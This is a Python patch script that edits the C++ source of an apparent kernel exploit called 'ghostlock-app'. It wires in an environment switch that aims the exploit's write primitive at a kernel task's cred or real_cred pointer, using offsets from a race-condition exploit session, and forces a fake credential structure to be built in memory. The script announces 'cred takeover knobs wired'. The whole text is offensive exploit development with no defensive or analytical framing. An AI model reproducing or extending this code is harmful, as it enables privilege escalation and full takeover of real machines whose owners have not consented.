p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

# new target selectors
old = "                    : std::getenv(\"GLK_TARGET_PAGE_OFF\") != nullptr"
assert old in s
new = nl.join([
    "                    : std::getenv(\"GLK_TARGET_TASK_CRED\") != nullptr",
    "                        ? static_cast<uint64_t>(",
    "                                  session::g_exploit_session.race.owner_task.load()) +",
    "                                  (std::getenv(\"GLK_TARGET_TASK_CRED\")[0] == 'r'",
    "                                           ? ::ghostlock::kernel::TASK_REAL_CRED_OFF",
    "                                           : ::ghostlock::kernel::TASK_CRED_OFF)",
    "                    : std::getenv(\"GLK_TARGET_PAGE_OFF\") != nullptr",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)

# make sure the fake cred is built whenever the cred target is used
p2 = r"ghostlock-app\src\core\support\util.cpp"
s2 = open(p2, encoding='utf-8', newline='').read()
nl2 = "\r\n" if "\r\n" in s2 else "\n"
old2 = "            if (write_layout.needs_credential_copy &&"
assert old2 in s2
new2 = nl.join([
    "            /* GLK_TARGET_TASK_CRED needs the page-resident fake cred even when the",
    "             * stock write layout would not have asked for it. */",
    "            const bool force_cred_copy =",
    "                    std::getenv(\"GLK_TARGET_TASK_CRED\") != nullptr;",
    "            if ((write_layout.needs_credential_copy || force_cred_copy) &&",
])
s2 = s2.replace(old2, new2, 1)
open(p2, 'w', encoding='utf-8', newline='').write(s2)
print("cred takeover knobs wired")
